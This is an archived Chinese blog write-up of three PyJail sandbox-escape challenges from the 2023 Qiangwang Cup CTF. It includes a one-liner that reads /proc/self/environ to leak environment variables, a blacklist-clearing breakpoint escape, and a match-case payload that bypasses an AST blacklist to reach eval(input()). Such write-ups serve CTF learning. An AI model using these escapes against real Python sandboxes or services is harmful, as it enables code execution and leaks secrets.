---
title: 【PyJail】2023 强网杯
author: woodwhale
blog_name: WoodWhale's Blog
blog_url: https://www.woodwhale.cn/
source_url: https://www.woodwhale.cn/2023-qwb-pyjail
published_at: '2023-12-22'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 2023年强网杯的三个pyjail...
license: 版权归原作者所有
content_hash: sha256:b174ef8385c896575cb556a70f53e7d0b0ce93800bc0ae6f989e81534d24b08b
---

> **原文标题**：【PyJail】2023 强网杯
> **作者 / 博客**：woodwhale（[WoodWhale's Blog](https://www.woodwhale.cn/)）
> **原文链接**：<https://www.woodwhale.cn/2023-qwb-pyjail>
> **发布日期**：2023-12-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 前言

水一水 2023 强网杯做了的几道题

## Pyjail ! It's myFILTER !!!

非预期直接读取环境变量

```python
{print(open("/proc/self/environ").read())}
```

## Pyjail ! It's myRevenge !!!

可以先使用help()查询`__main__` ，读取文件信息

两步走：

1. 删除blacklist
2. 执行breakpoint

```python
# 删除blacklist
{(z:=list(locals().values()),z[-2].clear(),"{inpu""t()}")[2]}
# 执行breakpoint
{locals()["__builtins__"].breakpoint()}
```

![pyjail](./images/01.webp)

## Pyjail ! It's myAST !!!!

```python
import ast

BAD_ATS = {
    ast.Attribute,  # . 调用
    ast.Subscript,  # [] 调用
    ast.comprehension,  # 推导式
    ast.Delete,  # del
    ast.Try,  # try
    ast.For,  # for
    ast.ExceptHandler,  # except
    ast.With,       # with
    ast.Import,     # import xxx
    ast.ImportFrom, # from xxx import yyy
    ast.Assign,     # a = xxx
    ast.AnnAssign,  # a: int = xxx
    ast.Constant,   # 114514
    ast.ClassDef,   # class
    ast.AsyncFunctionDef,   # async fun
}

BUILTINS = {
    "bool": bool,
    "set": set,
    "tuple": tuple,
    "round": round,
    "map": map,
    "len": len,
    "bytes": bytes,
    "dict": dict,
    "str": str,
    "all": all,
    "range": range,
    "enumerate": enumerate,
    "int": int,
    "zip": zip,
    "filter": filter,
    "list": list,
    "max": max,
    "float": float,
    "divmod": divmod,
    "unicode": str,
    "min": min,
    "range": range,
    "sum": sum,
    "abs": abs,
    "sorted": sorted,
    "repr": repr,
    "object": object,
    "isinstance": isinstance,
}

def is_safe(code):
    if type(code) is str and "__" in code:
        return False

    for x in ast.walk(compile(code, "<QWB7th>", "exec", flags=ast.PyCF_ONLY_AST)):
        if type(x) in BAD_ATS:
            return False

    return True

if __name__ == "__main__":
    user_input = ""
    while True:
        line = input()
        if line == "":
            break
        user_input += line
        user_input += "\n"
    if is_safe(user_input) and len(user_input) < 1800:
        res = exec(user_input, {"__builtins__": BUILTINS}, {})
```

只能用白名单内的ast和builtins，思路如下：

- 赋值语句可以使用海象运算符`:=`绕过，属于`ast.NamedExpr`，没有被ban
- 获取属性，可以使用python3.10的新特性——match case来一层层获取
- `__`可以使用`_＿`绕过

最后的exp其实很短，获取`len.__self__`拿到`builtins module`，然后获取`builtlins['eval']`和`builtins['input']`，最后`eval(input())`

```python
match len:
    case object(_＿self_＿=x):
        pass
match x:
    case object(eval=y):
        pass
match x:
    case object(input=z):
        y(z())
```
